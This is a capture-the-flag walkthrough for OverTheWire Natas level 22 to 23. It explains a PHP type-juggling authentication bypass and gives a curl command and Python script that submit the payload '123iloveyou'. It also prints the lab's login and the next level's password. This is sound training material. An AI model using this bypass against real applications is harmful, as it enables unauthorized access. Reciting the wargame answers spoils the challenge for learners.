---
title: "OverTheWire Natas — Level 22 → 23"
description: "A step by step tutorial for OverTheWire Natas Level 22 → 23."
pubDate: "2024-04-17"
slug: "overTheWire-Natas-Level-22-to-23"
category: "Web"
series: "natas"
seriesOrder: 23
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "type-juggling", "auth-bypass"]
officialUrl: "https://overthewire.org/wargames/natas/natas23.html"
comments: true
readingTime: 1
---

## Login

URL: [http://natas23.natas.labs.overthewire.org](http://natas23.natas.labs.overthewire.org)

Credentials: **natas23:dIUQcI3uSus1JEOSSWRAEXBG8KbR8tRs**

```bash
# Using curl (optional):
curl -u natas23:dIUQcI3uSus1JEOSSWRAEXBG8KbR8tRs 
  -d 'passwd=123iloveyou' 
  http://natas23.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-22-to-23/homepage.jpg)

---

## Task

Source:

```php
if (array_key_exists("passwd", $_REQUEST)) {
  if (strstr($_REQUEST["passwd"], "iloveyou") && ($_REQUEST["passwd"] > 10)) {
    echo "<br>The credentials for the next level are:<br>";
    echo "<pre>Username: natas24 Password: <censored></pre>";
  } else {
    echo "<br>Wrong!<br>";
  }
}
```

We need **two conditions**:

1. `passwd` **contains** `iloveyou` (`strstr()` just checks substring).
2. `passwd > 10` — here’s the catch: in PHP, when you compare a **string to a number**, PHP converts the string to a number.

* If the string **starts with digits**, those digits become the number.
* If it **doesn’t** start with digits, it becomes `0`.

So a value like **`123iloveyou`** converts to the number `123`, and `123 > 10` is true.

---

## Solution

Just post a password that starts with a number and contains `iloveyou`, e.g.:

```
123iloveyou
```

### With Python (optional)

```python
import requests

auth = ("natas23", "dIUQcI3uSus1JEOSSWRAEXBG8KbR8tRs")
data = {"passwd": "123iloveyou"}
r = requests.post("http://natas23.natas.labs.overthewire.org/", auth=auth, data=data)
print(r.text)
```


![result](/assets/images/natas/level-22-to-23/result.jpg)

---

## Password

```
MeuqmfJ8DDKuTr5pcvzFKSwlxedZYEWd
```

---

## Why it works

This is classic **PHP type juggling**:

* `strstr()` doesn’t require equality, only **substring**.
* `$_REQUEST["passwd"] > 10` coerces the string to a number, so **prefixing digits** satisfies the numeric comparison.

---

## Troubleshooting

* Still “Wrong!”? → Ensure your value **starts with digits** and **contains** `iloveyou`.
* Spaces before digits? → Leading spaces turn into `0` in numeric context. Avoid them.
* URL-encoding? → If you send via GET, make sure it’s properly encoded; POST is simpler.

---

**Nice job 🎉** You just beat a sneaky **substring + type-juggling** combo. On to **natas24**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
